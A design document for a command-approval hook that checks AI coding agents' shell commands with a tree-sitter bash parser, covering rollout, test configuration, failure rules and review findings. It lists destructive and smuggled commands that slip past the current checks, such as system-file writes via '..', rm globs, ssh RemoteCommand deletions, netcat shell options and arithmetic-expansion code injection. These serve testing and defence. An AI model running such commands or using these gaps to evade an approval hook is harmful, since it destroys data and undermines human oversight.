5. Release criteria before the live config switches to classifier "ast": a) zero AST wrong-allows against the reviewed corpus ground truth; b) every disagreement in the replay reviewed; c) all suites green under powershell.exe 5.1 and pwsh 7; d) p95 added latency <= 400 ms with a cold sidecar.

6. Rollback is one config line: "classifier": "legacy".

### 8.11 Packaging and the native path (D-1, D-12)

1. tools/bash-ast/requirements.lock pins tree-sitter==0.25.2 and tree-sitter-bash==0.25.1 with --hash= lines for every prebuilt cp310-abi3 wheel the project supports: Windows x64, Linux x64 and arm64, macOS x64 and arm64 (review M4).
2. src/Install-BashAst.ps1: a) checks that the base Python is 3.10 or newer; b) default -VenvPath is $HOME/.pretoolhook/venv-bash-ast (review M3); c) installs with pip --require-hashes --only-binary=:all: -r requirements.lock; d) prints the bash_ast.executable value to put into config.local.json.
3. -FromClone (or bash_ast.tree_sitter_bash_path set): installs tree-sitter, setuptools and wheel from the hash-pinned lock file first, then pip install --no-deps --no-build-isolation <clone> (C compiler needed), after checking that src/parser.c, src/scanner.c and tree-sitter.json exist. A local folder cannot be hash-checked, and build isolation would download unpinned build tools, hence the two flags (review M4).
4. The handshake compares versions with expected_versions and, when tree_sitter_bash_path is readable, with the clone's tree-sitter.json version. A mismatch => parser unavailable (D-2).
5. Native backend later: compile the clone's src/parser.c and src/scanner.c with the tree-sitter runtime into bash_ast.dll, .so or .dylib, and port the walker (about 400 lines) to C# behind the same Get-BashAst contract. The contract tests are the acceptance gate: both backends must produce identical JSON for every golden case. This removes the 270 ms cold start and the Python dependency.

### 8.12 Configuration rollout -- test fixtures and config.local.json

No configuration relies on the absent-block default of D-6 item 4. Every test configuration that can reach bash parsing, and config.local.json, carry an explicit bash_ast block. This keeps every existing test case valid while the AST classifier is built, and makes the switch to "ast" a deliberate, reviewed edit per file.

This design does not change any configuration file. The changes below are made by the implementation slices (spec S0 and S7) and, for config.local.json, by the user.

#### 8.12.1 Block added to existing test configuration files

```json
"_comment_bash_ast": "Pinned to legacy (bash AST design); spec S7 switches it",
"bash_ast": {
  "classifier": "legacy",
  "log_both": false
}
```

1. classifier "legacy": the legacy classifier decides, exactly as today.
2. log_both false: the AST pass does not run, so these suites need no Python and no sidecar, and their run time does not change.
3. The comment key sits at the top level, where "_comment_..." keys are already allowed; unknown keys inside bash_ast are rejected by validation.

#### 8.12.2 Which files get the block

Rule: every config*.json of a test suite that has at least one Linux test case. A case counts as a Linux test case when it:

1. contains a Linux or CLI command (Get-CommandDomain returns linux, docker, kubernetes or terraform), or
2. contains a bash wrapper (ssh, bash -c, sh -c, docker exec), or
3. is sent as tool "Bash" with agent ClaudeCode on Windows, which the outer-shell table (Section 6, rule 4) routes to bash even when the command is PowerShell.

Result of the inventory (2026-12-21): 91 of the 100 test configuration files, in these 21 test folders (number of files in brackets):

```text
test\config\ask-notification (4)
test\config\ast-cli-python (17)
test\config\chef-parameter-commands (1)
test\config\editable-delete (1)
test\config\git-parameter-commands (1)
test\config\harness-contracts (5)
test\config\hook-simulation (1)
test\config\live (2)
test\config\llm-override-tools (3)
test\config\llm-review (10)
test\config\llm-third-opinion (12)
test\config\ps-alias (1)
test\config\safe-expr-regex (4)
test\config\script-drilldown (11)
test\config\tar-parameter-commands (1)
test\config\test-strictness-gate\normal (1)
test\config\test-strictness-gate\strict (1)
test\config\test-strictness-gate\tool-gate (3)
test\config\tool-gate (9)
test\config\trusted-programs (1)
test\config\trusted-programs-regex (2)
```

Notes:

1. safe-expr-regex and harness-contracts have no Linux commands, but all their command cases are sent as Claude Code tool "Bash" (rule 3).
2. The deliberately invalid fixtures (config.bad-*.json and similar) get the block too. The block is valid, so each file still fails to load for its intended reason.
3. Not changed, with the reason: a) test\config\approval-interface-probe (1 file): PowerShell commands sent by Copilot only; Copilot on Windows stays on the PowerShell path; b) test\config\workspace-roots (8 files): only Write (file-path) tool payloads, which never reach command parsing.
4. The full per-file list is in spec S0.

#### 8.12.3 Keeping the pin when fixtures are refreshed

1. test\config\live\Sync-Fixtures.ps1 copies the repo-root config.json into the live fixtures. From S1 the root config carries its own bash_ast block, and from S7 it says "ast". The script therefore replaces the copied bash_ast block with the pinned block of Section 8.12.1, and refuses to finish if it cannot do so, in the same style as its existing safety guards (LLM enabled, strictness not normal).
2. Runners that derive a configuration from a fixture file in code (for example by copying it to a temporary folder and changing a key) inherit the pin.
3. TestRunner.ps1 falls back to the repo-root config.json when -ConfigPath is not given. Every registered suite passes -ConfigPath today. For manual runs TestRunner prints a warning on that fallback, because from S7 the root config says "ast".

#### 8.12.4 The new bash-ast suite

test\config\bash-ast\config.json and its variants carry their own bash_ast block with classifier "ast" and log_both true (spec S3.4). They are the only test configurations that use the AST classifier before S7.

#### 8.12.5 Switching existing suites to "ast" (spec S7)

1. Suite by suite, the pinned block is changed to classifier "ast" after that suite's expectations have been re-checked under the AST classifier.
2. Every changed expectation is listed in PROGRESS.md with its reason.
3. A suite whose cases cannot all be justified under "ast" stays pinned, with the open cases listed, until they are resolved.
4. Cases written as copilot-command with tool-name "Bash" carry PowerShell text, but TestRunner's default agent is ClaudeCode, which the outer-shell table routes to bash on Windows. When their suite switches, such cases get ide="Copilot" (their real origin). Example: LlmED-L5 of editable-delete.llm, "Get-Date ; rm /tmp/x -Exclude C:\Windows\*", whose veto expectation depends on PowerShell semantics (review v2 V2-B6).

#### 8.12.6 config.local.json (added by the user)

Phase 1, from S1 to S6: the legacy classifier decides; the AST classifier runs next to it and both results are logged (D-6). powershell_native_args is "standard", because the terminals on this PC are pwsh 7.x (decision of 2026-12-21).

```json
"bash_ast": {
  "classifier": "legacy",
  "log_both": true,
  "executable": "C:\\Users\\fxu\\.pretoolhook\\venv-bash-ast\\Scripts\\python.exe",
  "tree_sitter_bash_path": "C:\\git\\github\\tree-sitter-bash",
  "arithmetic_values": "strict",
  "on_unavailable": "ask"
},
"shell_resolution": {
  "powershell_native_args": "standard"
}
```

Phase 2, from S7: the same block with "classifier": "ast".

Notes:

1. executable is the default path of src\Install-BashAst.ps1 on this PC; another PC uses its own path.
2. shell_resolution may list only powershell_native_args; missing rules and default take the built-in table of Section 6.
3. While classifier is "legacy", a parser failure never changes a decision; it is only recorded in the bash_ast log block (Section 10 item 7).
4. Rollback at any time: set "classifier" back to "legacy".
5. arithmetic_values is written out although "strict" is the default, so the rollback to "lenient" (Section 8.4.8 item 2) is a one-word edit if strict causes too many false asks.

## 9. What Changes and What Stays

### 9.1 Retired for bash input

Selected only by classifier "legacy" and kept for the dual-run log. Deleted after the release criteria in Section 8.10 have held for a full review period:

1. Split-BashTopLevel (Parser.ps1 line 246)
2. The non-PowerShell branch of Split-Commands (Parser.ps1 line 1092)
3. Split-NotInQuotes and Split-OperatorNotInQuotes (Parser.ps1 lines 1383, 1464)
4. Get-ParenGroupContents (Parser.ps1 line 1333)
5. The ssh, docker and bash -c branches of Find-NestedCommands (line 1867, ssh at 2062) and Get-NestedInnerSegments (line 1850)
6. Split-SubshellCommands (Parser.ps1 line 2328)
7. Test-PairedBashBackticks (Parser.ps1 line 628)
8. Test-RedirectionTarget for bash (Parser.ps1 line 2802)
9. The stdin text joins in Invoke-ClassifyEngine (Classifier.ps1 about 640 to 1050)
10. The whole-line remote wrapper regex for ssh and docker exec (Classifier.ps1 about line 1146)
11. The string re-join in Expand-CommandWrapper (Resolver.ps1 line 821)
12. Resolve-ShellBody (Resolver.ps1 line 1351) and the Step 2.5 fragment allowances (Resolver.ps1 lines 2468 to 2770) for AST input

### 9.2 Unchanged

PowerShell AST path for PowerShell syntax, config rule sections and their matching (Step 1, Step 7), trusted programs, the path policy ladder (apart from 9.3), stdin gate core, inline Python certification core, LLM review, log format (one added field), IDE output shaping.

### 9.3 Shared fixes that also change the legacy classifier

These are live bugs in shared code, found by the review and confirmed on the current hook. They are fixed for both classifiers, with red tests against legacy too:

1. ".." normalization in ConvertTo-CanonicalWritePath and Resolve-PathPolicy; system_paths checked before the temp-folder check (D-7 item 4):

```text
echo hi > /tmp/../etc/passwd    -> today ALLOW, now ask
```

2. Deletion targets for rm, rmdir and unlink in Step 0g-delete (D-10 item 4). The legacy path keeps today's -Path, -LiteralPath, -Filter, -Include and -Exclude handling, because "rm" there may be PowerShell's Remove-Item alias, and a relative target asks when the call changes folder (review v2 V2-B6):

```text
rm -rf /tmp/ok.txt *    -> today ALLOW, now ask
```

```text
rm /tmp/$X.txt          -> today ALLOW, now ask
cd /etc && rm ./passwd  -> today ALLOW, now ask
```

3. /dev/null, /dev/stdout, /dev/stderr and /dev/fd/N are allowed inside Resolve-PathPolicy itself, and NUL only for a local path on a Windows host (today only Test-RedirectionTarget knows them). "-" is never allowed there: it is a file name, except for a write_path option with "dash_is_stdout" (D-8 items 2 and 3, review v2 V2-B4).
4. Get-ShellParameterMap reads whole-word options, honours "double_dash_ends_options" and stops treating POSIX paths as DOS-style options (Section 8.9.1). With the S6 find entry this keeps "find /opt/app -delete" an ask for the legacy classifier too (review v2 V2-B1).

## 10. Failure Handling

1. Bash syntax error, MISSING node or grammar gap => ask, the reason names the line.
2. Dynamic command name, dynamic argument to a command outside dynamic_args_safe, dynamic redirect target or deletion operand, or PowerShell-expanded remote text => ask.
3. A variable name with a subscript or expansion, text evaluated as arithmetic, or an indirect variable reference (Section 8.4.8) => ask.
4. Depth above max_depth, request budget exceeded, text above max_text_bytes => ask.
5. Interpreter missing, version mismatch, start-up or request timeout, wall-clock budget used up, crash, malformed output => bash_ast.on_unavailable (default ask).
6. PowerShell parse error with outer shell PowerShell => ask, never a regex fallback.
7. Classifier "legacy" and any AST failure => the legacy decision stands; the failure is logged in the bash_ast block.

## 11. Test Plan (summary; details in the spec)

1. Contract tests (test/config/bash-ast/test_bash_ast.py): golden JSON per construct. The same tests are the acceptance suite for the future native backend.
2. New suite test/config/bash-ast/ with its own config.json (per CLAUDE.md).
3. TestRunner additions: per-case host-os, ide, outer-shell and bash-classifier attributes; new assertions subresult-origin, ast-decision, legacy-decision and shell-source. The configuration files of every existing suite with Linux test cases (91 files, Section 8.12.2) get an explicit bash_ast block pinned to "legacy" in S0, so their existing cases keep passing unchanged until S7.
4. Registered ONCE in Run-AllTests.ps1; test/config/bash-ast/Run-Tests.ps1 runs every XML slice under powershell.exe 5.1 AND pwsh 7 itself, like the ps-alias and ast-cli-python suites (review M3).
5. Golden argument-list tests for Get-NativeArgv, captured from a real argument printer under both PowerShell versions (Section 8.6 item 8).

6. Expectation review: existing suites re-run with bash-classifier="ast"; the 82 cases with bash-only syntax and the 293 ssh cases get reviewed expectations.
7. Corpus replay: ssh.txt (292) and the Linux Claude and Codex logs, through Simulate-Hook.ps1 -OuterShell ... -DisableLlm.

## 12. Delivery Slices

1. S0 -- Baseline on both runtimes; TestRunner host-os, ide, outer-shell, bash-classifier; $script:BashAstOverride seam; bash-ast suite registered once, running both runtimes inside; the pinned bash_ast block added to the 91 existing test configuration files, Sync-Fixtures.ps1 keeps the pin, TestRunner warns on the repo-root fallback (Section 8.12). Live change: none.
2. S1 -- bash_ast.py and contract tests, including the sidecar fixes of review B4, B7 (subscript names), B9, B15 and m2, the line field, and the arith and argv_indirect fields (review v2 V2-B2), the test_names field, default-value expansion assignments and the G6 guard (review v3 V3-2, V3-3); installer and lock file (review M4); bash_ast config schema with the absent-block default (review B13), max_wall_ms (review m3) and arithmetic_values. Live change: none.
3. S2 -- Get-IdeDetection, Resolve-OuterShell, shell_resolution schema; Hook.ps1 and Classifier.ps1 wiring; shell logged on every record and stamped on the classify result (review B17). Live change: none.
4. S3 -- Get-BashAst session and wall-clock budget, BashFrontEnd, Expand-BashInvocation (Sections 8.4.1 to 8.4.8: review B5, B6, B7, B10, B11 and review v2 V2-B2, V2-B5), Resolve-RedirectPolicy, D-7 and D-10, the shared fixes of Section 9.3 items 1 to 3 (review B2, B3, review v2 V2-B4, V2-B6), dual-run with per-pass state reset (review B17), tier stamping (review M1), inline Python handling (review M5). Live change: the Section 9.3 fixes only.
5. S4 -- Get-NativeArgv with golden argument lists (review B8); outer PowerShell integration (review B14); ssh option rules, including the local-command options of D-9 item 6 (review v2 V2-B3), and the ssh config entry (D-9). Live change: none (logged only).
6. S5 -- script_drilldown bash runner, producer rule, operand order and reason templates (review B16); inline literal bodies. Live change: none.
7. S6 -- write_path rule kind (D-8, review B12, review v2 V2-B4), the parameter parsing changes of Section 8.9.1 and Section 9.3 item 4 (review v2 V2-B1), and the Section 15 rules (review B1, B18, review v2 V2-B5, V2-M1); Simulate-Hook.ps1 -OuterShell and -DisableLlm (review M2); corpus replay; disagreement review. Live change: the new command rules and the Section 9.3 item 4 parser change.
8. S7 -- Shipped config.json and config.local.json switch to classifier "ast"; existing suites switch from the pinned "legacy" block to "ast" one by one after their expectations are re-checked (Section 8.12.5); CURRENT-DESIGN.md updated; later, legacy bash code retired in its own commit. Live change: yes.

## 13. Risks and Mitigations

1. tree-sitter-bash differs from real bash -> grammar-gap register with fail-closed guards; the dual-run log surfaces new gaps; pinned version.

2. Python or packages missing on a PC -> on_unavailable, installer, version handshake, wall-clock budget; native backend later.
3. Agent detected wrongly, so the wrong outer shell is used -> Decisive flag falls back to the OS default; parse guard; shell source logged.
4. PowerShell native argument quirks (Legacy quoting, dropped empty strings, split words, --%, splatting) -> both argument lists always computed; golden argument-list tests captured from both PowerShell versions.
5. The remote login shell is not bash (fish, csh) -> documented assumption; tree-sitter-bash covers POSIX sh, bash and dash; zsh-only syntax parses as bash or fails (ask).
6. Remote home or folder unknown (sudo -u app, cd through a variable, pushd) -> relative writes and deletes ask (Section 8.4.4).
7. Latency -> lazy start, one process per hook call, 269 ms cold and 0.31 ms warm measured, 2,200 ms wall-clock budget under the 3,000 ms hard cap.
8. Strict arithmetic (Section 8.4.8) asks more often than expected -> one config line, bash_ast.arithmetic_values "lenient"; the dual-run log shows how often the rule fires (measured on the current corpora: no bash arithmetic at all).
9. Accepted by decision -> see Section 5.13.

## 14. Decision Record (questions resolved on 2026-12-21)

1. Shadow first, or decide with the new classifier? Both run; classifier "ast" (default) or "legacy"; both always logged (D-6). Refined by review B13: a config with no bash_ast block at all keeps "legacy", so old configs and test fixtures are unaffected; the shipped config.json moves to "ast" in S7.
2. Write redirects on a remote server? Same editable_paths, system_paths and strictness ladder as local, with the remote-home and no-local-folder adaptations and ".." normalization (D-7).
3. curl -o and similar options? New write_path rule kind using the same ladder (D-8).
4. ssh with no remote command? Allowed; ssh is a wrapper in CLI_Tools.strictness_gated (D-9). -o RemoteCommand counts as a remote command.
5. Remote deletions? Same path rules as local deletions, with argument-list targets; R2 superseded for the AST classifier (D-10).
6. Protected paths inside editable folders? Not added (D-11).
7. Where is the tree-sitter-bash clone? Per-PC key bash_ast.tree_sitter_bash_path; not needed at run time with the Python backend (D-12).
8. How do existing test suites stay green? The configuration files of every suite with Linux test cases (91 files) get an explicit bash_ast block pinned to "legacy"; they switch to "ast" in S7 after review. config.local.json gets its own explicit block, added by the user (Section 8.12).
9. powershell_native_args on this PC? "standard" in config.local.json (all terminals are pwsh 7.x); the generic default stays "both" (Section 8.6 item 10).
10. Arithmetic on values known only at run time (review v2 V2-B2)? Both behaviours are kept behind bash_ast.arithmetic_values: "strict" (default) asks unless the value is provably a number; "lenient" trusts values from command output and the environment. Text written in the command itself is always checked. Chosen by the user on 2026-12-21 (Section 8.4.8).

## 15. Command-Knowledge Rules Added in S6

A parser cannot know what an option means. S6 adds these rules (Section 8.9 shows the config form):

1. write_path rules: curl -o and --output (with "dash_is_stdout": true); find -fprint, -fprint0, -fprintf, -fls; sort -o and --output; git --output for every git subcommand (log, diff and show), replacing today's strictness_gated rule.
2. find gets a parameter_commands entry with "default": "read-only", "double_dash_ends_options": false, AND modifying "present" rules for -delete, -exec, -execdir, -ok and -okdir. Without them the new entry would decide before the Linux.read_only find regex and allow "find /opt/app -delete", which asks today (review B1). The rules only fire with the parameter parsing changes of Section 8.9.1, because today -delete is split into one-letter flags (review v2 V2-B1).
3. history: the Linux.read_only pattern "history *" is replaced by "history\z" and "history [0-9]+\z", and "history -*" moves to Linux.modifying. Today "history -c" and "history -w /etc/x" are allowed, because Step 1 checks read_only before modifying (review B1).
4. modifying rules: curl -K and --config; git --ext-diff (log, diff and show).
5. denied environment variables, new: PAGER, BASH_ENV, ENV, PROMPT_COMMAND, PS4 and CDPATH (Section 8.4.8 item 4). Already built in today and kept: PATH, LD_PRELOAD, LD_LIBRARY_PATH, GIT_PAGER, GIT_SSH_COMMAND (review B18).
6. git -c core.pager=... already asks today (regex_outside allowlist); it becomes a non-regression pin, not a red test (review B18).
7. ln stays strictness_gated (a policy choice).
8. Read-only registry entries for diagnostics that still ask today. ssh-keygen fingerprint listing is a CLI_Tools.read_only tier entry so the stdin gate can certify it (review B18). nc and splunk use the allowlist patterns P1 and P2 of Section 8.9 (review v2 V2-M1):

```bash
splunk btool outputs list --debug
nc -zv inputs1.example.com 9997
cat ~/.ssh/authorized_keys | ssh-keygen -lf -
```

9. Linux.read_only gains basename, dirname, readlink, realpath, egrep, fgrep and zgrep. They are already in dynamic_args_safe but were in no tier, so a bare call asked as an unknown command (review v2 V2-B5). pwd is a safe builtin (Section 8.4.7) and needs no entry.

## 16. Prototype Evidence

1. prototype/bash_ast.py -- the sidecar walker; about 90 percent of the production helper. The review's sidecar findings (B4, B7, B9, B15, m2) were reproduced on it and are fixed in the production helper, not in the prototype.
2. prototype/proto_driver.ps1 -- wires the sidecar into the existing Resolve-Command and path policy; runs the 154 probes in both views and the 292-command corpus. It calls Resolve-Command without the AST-mode rules of Section 8.7, which is why it did not surface review B11.
3. prototype/probe-cases.json -- the 154 probes with expected results.
4. Re-run (needs a Python with tree-sitter 0.25.2 and tree-sitter-bash 0.25.1):

```powershell
pwsh -NoProfile -File docs\superpowers\specs\2026-12-21\prototype\proto_driver.ps1
```

## 17. Review Disposition (2026-12-21)

Every finding of bash-ast-linux-parsing-review.md was re-checked independently: against the source code, by running the current hook, by running real bash (Git Bash), powershell.exe 5.1, pwsh 7 and OpenSSH ssh -G, or against the prototype sidecar.

### 17.1 Blocking findings

1. B1 -- valid. Step 7 decides before Step 1, so a new find entry needs modifying rules; history -c and history -w /etc/x are allowed today. Fixed in D-8 item 7, Sections 8.9 and 15.
2. B2 -- valid, live bug: echo hi > /tmp/../etc/passwd is allowed today. Fixed in D-7 item 4 and Section 9.3.
3. B3 -- valid, live bug: rm -rf /tmp/ok.txt * and rm /tmp/$X.txt are allowed today. Fixed in D-10 items 3 and 4 and Section 9.3.
4. B4 -- valid (prototype drops the redirect; bash truncates the file and applies a function definition's redirect on every call). Fixed in Section 8.3 item 6.
5. B5 -- valid. Fixed in Section 8.4.6.
6. B6 -- valid. Fixed in Section 8.4.5.
7. B7 -- valid; all four forms change PATH in real bash. Extended with read, mapfile and name references, found during verification. Fixed in Section 8.4.2.
8. B8 -- valid, with one wrong detail: -oProxyCommand=calc.exe reaches the program as two arguments, not one. The Legacy trailing-backslash case and the dropped empty string were reproduced on powershell.exe 5.1; revision 1's claim that the modes only differ on double quotes was wrong. Fixed in Sections 8.5.6 and 8.6.
9. B9 -- valid (surrogate output crash, \U overflow, NUL kept although bash truncates, glob redirect targets marked static). Fixed in Sections 8.2 and 8.3, gap G5.
10. B10 -- valid, including a live local bug: cd /etc && echo hi > motd is allowed today. Fixed in Section 8.4.4.
11. B11 -- valid and stronger than stated: a bare cat allowed by the structural fallback is also rejected by the stdin gate, which certifies only explicit read_only results. Fixed in Section 8.4.7.

12. B12 -- valid (values starting with "/" are refused by the parameter parser; Resolve-PathPolicy asks on /dev/null). Fixed in D-8 and Section 9.3.
13. B13 -- valid (several suites call Invoke-Classify with ClaudeCode + Bash and PowerShell text). Fixed in D-6 item 4.
14. B14 -- valid; one claim overstated: ssh h1 "sh -s" < "C:\x.sh" asks today through the stdin gate, it is not allowed. The design gap (no explicit PowerShell parse-error rule) is real. Fixed in Section 8.7 item 3.
15. B15 -- valid. Fixed in Section 8.3 item 7.
16. B16 -- valid (reason templates, missing line field, Get-Content producer, shell operand order and --rcfile, the last two verified in bash). Fixed in Sections 8.2, 8.5.1 and 8.8.
17. B17 -- valid. Hook.ps1 already detects the IDE before canonicalising the payload; the design now states that Get-IdeDetection keeps that position. Fixed in D-6 item 6 and Section 8.7 items 9 and 10.
18. B18 -- valid. Fixed in Sections 8.9 and 15.

### 17.2 Major and minor findings

1. M1 -- mostly valid. Sub-command inflation matters with the generic config (complex_min_subcommands 2); the live config uses 1. Fixed in D-8 item 5, D-9 item 5 and Section 8.7 item 5.
2. M2 -- partly valid. ClaudeCode + Bash on Windows already maps to bash through the table; Codex and Copilot-shaped replays need -OuterShell; -DisableLlm is needed. Fixed in Section 8.10 item 4.
3. M3 -- partly valid. "Register once, run both runtimes inside" and the default virtual-environment path are adopted (Sections 8.11 and 11). The "missing comma" in Run-AllTests.ps1 is NOT a bug: inside @(...) a new line separates elements; the file parses with 0 errors and the array has both entries on 5.1 and 7.
4. M4 -- valid. Fixed in Section 8.11.
5. M5 -- valid. Fixed in Section 8.7 item 7.
6. m1 -- valid; the spec now states one default per field.
7. m2 -- valid. Fixed in Section 8.2 field rule 7.
8. m3 -- valid. Fixed in Section 8.2 session item 6.
9. m4 -- valid. Fixed in Sections 8.5.1 to 8.5.3.

### 17.3 Additional findings during verification

1. ssh -o RemoteCommand="rm -rf /opt/app" web1 runs a remote command with no positional command (verified with ssh -G). Under revision 1 it would have been allowed as "ssh with no remote command". Fixed in D-9 item 7.

2. read PATH, mapfile and declare -n (name reference) also overwrite protected variables (verified in bash). Fixed in Section 8.4.2.
3. -o:ProxyCommand="calc.exe" reaches the program as the single argument "-o:ProxyCommand=calc.exe". Recorded in Section 8.6 item 4.

### 17.4 Review v2 disposition (2026-12-21)

Every finding of bash-ast-linux-parsing-review-v2.md was re-checked: against Resolver.ps1 and ConfigLoader.ps1 on HEAD, by running the current hook functions, in Git Bash 5.2 with a marker that only appears when hidden code really runs, with Windows OpenSSH 9.5p2 and Git Bash OpenSSH 9.7p1, and against the test suites.

1. V2-B1 -- valid; all three points reproduced. "find /opt/app -delete" records the flags -d -e -l -e -t -e and is allowed by the entry default; nothing after "--" is scanned although GNU find still runs predicates there ("find -- dd/sub -delete" deleted the folder); a write_path rule without "decision" would never be evaluated. Found during verification: "/opt/app" is recorded as a DOS-style option. Fixed in D-8 item 4, Sections 8.9.1, 9.3 item 4 and 15 items 1 and 2. The "git show" bonus is adopted (verified that git show --output writes a file).
2. V2-B2 -- valid, and wider than reported. All five cases run hidden code. So do [[ X -eq 0 ]], ((X)), $((x)), $[x], let, ${!x}, ${a[x]}, ${v:x}, a[x]=, typeset -i, for (()) over a variable, read NAME, unset on an existing array, mapfile -C and PS4 with set -x. A first probe also reported test -eq, printf %d, shift and sleep, but those were false positives (the error message echoed the payload); re-checked with a runtime-only marker, they do not run code. Fixed in Section 8.4.8, with the arithmetic_values switch chosen by the user (Section 14 item 10).
3. V2-B3 -- valid in effect, wrong premise, and the proposed fix would misjudge Windows. Windows OpenSSH runs ProxyCommand with NO shell (verified: a cmd built-in fails with CreateProcessW error 2; single quotes split words; >, && and %VAR% reach the program literally). Git Bash's ssh runs it with $SHELL -c (verified: a redirect worked). Parsing the Windows value as bash, as the review proposes, would treat 'a b' as one word where the program receives two. The dos_cmd false allows quoted by the review were reproduced. Fixed in D-9 item 6.
4. V2-B4 -- valid; the proposed fix is still too wide. sort -o - and find -fprint - create a file named "-" (verified); only curl -o - writes to standard output (verified). Fixed with the rule key "dash_is_stdout" (D-8 items 2 and 3, Sections 8.4.3 and 9.3 item 3). Found during verification: NUL is a discard device only on Windows, so it now counts only for local Windows paths.
5. V2-B5 -- valid (no pwd in any config tier). Fixed in Section 8.4.7 item 2 and Section 15 item 9.
6. V2-B6 -- valid: LlmED-L5 needs the -Exclude value skipped. Fixed in D-10 item 4 and Section 9.3 item 2; no existing test expects allow for rm with a glob or a bare name, or combines cd with rm, so the legacy change breaks no case. Found during verification: the review's fix alone would turn "cd /etc && rm passwd" into an allow, and with the live config HEAD already allows "cd /etc && rm ./passwd" and "cd /etc && rm passwd.txt" (the delete is resolved against this PC's folder). D-10 item 4 b) closes all three. At S7 the case gets ide="Copilot" (Section 8.12.5 item 4).
7. V2-M1 -- all three points valid. HEAD's Load-Config ignores the unknown top-level bash_ast key (verified by loading a pinned fixture), so S0 checks the raw block and S1 checks the compiled one (spec). S3.7 gets its environment line (spec). nc and splunk get allowlist patterns P1 and P2 in Section 8.9. The review's suggested nc pattern is not used: tested, it allows clustered options and unlisted exec options ("nc -zv -ve /bin/sh h 1", "nc -zv -le h 1", "nc -zv h 80 --lua-exec x.lua" all match), so P1 lists the allowed options instead of the forbidden ones.

### 17.5 Review v3 disposition (2026-12-21)

Every finding of bash-ast-linux-parsing-review-v3.md was re-checked by parsing the samples with tree-sitter-bash 0.25.1 (the pinned Python binding), against prototype/bash_ast.py, in Git Bash 5.2 with the runtime-only marker, and with Windows OpenSSH 9.5p2. The hook log of 2026-12-21 (c:\temp\logs\prehook\2026-12-21.copilot.log, 176 calls) was checked as well: every Git Bash and ssh probe of this review cycle, including the reviewer's ${CDPATH:=/c} probe, was asked by the current hook, and no allowed call carried bash text, so it adds no new case.

1. V3-1 -- valid. (( 'a[$(rm -rf /x)]' )) is one raw_string inside a compound_statement whose first child is "(("; there is no rm node. The double quoted form does contain a command_substitution. Rule 2 b of Section 8.4.8 still asks for both. Fixed in Section 8.2 field rule 1 and spec BA-S1-43 (split into a single-quoted and a double-quoted case).
2. V3-2 -- valid. The prototype emits only "[" or "[[" for a test_command, so [ -v 'a[...]' ] and [[ -v ... ]] hid their names. Fixed with the test_names field (Section 8.2 field rule 10, Section 8.4.8 rule 1). Found during verification: tree-sitter-bash reads [ -v x -a -R y ] as -v applied to "x -a -R y"; such an operand is reported with static false and asks.
3. V3-3 -- valid, all three points. a) ${CDPATH:=/} and ${CDPATH=/} assign CDPATH (verified). Fixed in Section 8.2 field rule 6 and Section 8.4.2 item 1. b) printf -v, read, ${x:=...}, a "for x in" word and mapfile each carry hidden code into a later $((x)) (verified). The strict rule only looked at plain assignments, so "x=1; printf -v x '...'; echo $((x))" would have passed. Fixed in Section 8.4.8 rule 2 c, which now lists every kind of write. The review's choice (these writes are untrusted in both settings) is adopted: read, mapfile and getopts already ask as unknown commands, and printf with run-time arguments already asks as a dynamic argument, so it costs no allow. c) Windows ProxyCommand program names are normalised before the shell check, and %p and %r get defaults. Fixed in D-9 item 6 b and d. Found during verification: a .bat or .cmd program runs through cmd.exe, so & splits the line again (verified with a harmless batch file); such programs ask.
4. Found during verification: assigning text to RANDOM, SRANDOM, OPTIND or HISTCMD runs hidden code at assignment time, because bash evaluates their values as arithmetic (verified; SECONDS, LINENO, COLUMNS and the other specials checked do not). Fixed in Section 8.4.8 rule 2.
5. Found during verification: a parser divergence. Inside double quotes, "${u:-'$(cmd)'}" (also -, :=, =, :+ and +) runs cmd in bash, while tree-sitter-bash shows the quoted part as plain text, so the AST classifier would have allowed "echo "${u:-'$(rm -rf /opt/app)'}"" (echo is in dynamic_args_safe). Added as grammar gap G6 with a fail-closed guard (Section 8.3).
